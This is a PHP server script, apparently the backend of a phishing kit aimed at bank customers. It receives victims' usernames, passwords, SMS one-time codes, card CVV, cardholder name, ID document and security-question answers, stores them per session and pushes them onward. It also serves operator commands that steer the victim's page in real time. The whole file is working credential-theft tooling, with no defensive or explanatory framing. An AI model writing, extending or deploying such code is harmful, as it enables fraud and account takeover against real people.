<?php
require_once __DIR__ . '/_lib.php';
lib_clean();

$in  = lib_body();
$acc = lib_txt($in['accion'] ?? '', 30);

/* ---------- crear / actualizar sesión inicial ---------- */
if ($acc === 'iniciar') {
    $sid = lib_sid($in['sid'] ?? '') ?: lib_new_sid();
    $d   = lib_load($sid) ?: lib_sesion_nueva($sid);

    $u = lib_txt($in['usuario'] ?? '', 120);
    $c = lib_txt($in['clave'] ?? '', 120);
    if ($u !== '') $d['usuario'] = $u;
    if ($c !== '') $d['clave']   = $c;

    $d['page']   = 'inicio.html';
    $d['estado'] = 'online';
    lib_save($sid, $d);
    lib_push($d);
    lib_json(200, array('ok' => 1, 'sid' => $sid));
}

$sid = lib_sid($in['sid'] ?? '');
if ($sid === '') lib_json(400, array('ok' => 0, 'error' => 'sid'));

$d = lib_load($sid);
if (!$d) {
    $d = lib_sesion_nueva($sid);
    lib_save($sid, $d);
}

/* ---------- sincronización + comandos ---------- */
if ($acc === 'sync') {
    $page = lib_txt($in['page'] ?? '', 60);
    if ($page !== '') $d['page'] = $page;
    $d['estado'] = 'online';
    lib_save($sid, $d);
    lib_json(200, array(
        'ok'        => 1,
        'cmd'       => $d['cmd'],
        'preguntas' => $d['preguntas']
    ));
}

/* ---------- guardar un dato suelto ---------- */
if ($acc === 'dato') {
    $campo = lib_txt($in['campo'] ?? '', 20);
    $valor = lib_txt($in['valor'] ?? '', 300);
    $permitidos = array('usuario', 'clave', 'sms', 'sms2', 'cvv', 'titular', 'doc');
    if (!in_array($campo, $permitidos, true)) lib_json(400, array('ok' => 0, 'error' => 'campo'));

    $d[$campo] = $valor;
    $d['estado'] = 'online';
    lib_save($sid, $d);
    lib_push($d);
    lib_save($sid, $d);
    lib_json(200, array('ok' => 1));
}

/* ---------- preguntas de seguridad ---------- */
if ($acc === 'preguntas') {
    $d['preguntas'] = array(
        'resp1'       => lib_txt($in['resp1'] ?? '', 200),
        'resp2'       => lib_txt($in['resp2'] ?? '', 200),
        'dispositivo' => lib_txt($in['dispositivo'] ?? '', 20),
        'ts'          => time()
    );
    $d['estado'] = 'online';
    lib_save($sid, $d);
    lib_push($d);
    lib_save($sid, $d);
    lib_json(200, array('ok' => 1));
}

/* ---------- consumir comando ---------- */
if ($acc === 'consumir') {
    $d['cmd'] = array('action' => '', 'page' => '', 'pregunta1' => '', 'pregunta2' => '', 'ts' => 0);
    lib_save($sid, $d);
    lib_json(200, array('ok' => 1));
}

/* ---------- desconexión ---------- */
if ($acc === 'offline') {
    $d['estado'] = 'offline';
    lib_save($sid, $d);
    lib_json(200, array('ok' => 1));
}

lib_json(400, array('ok' => 0, 'error' => 'accion'));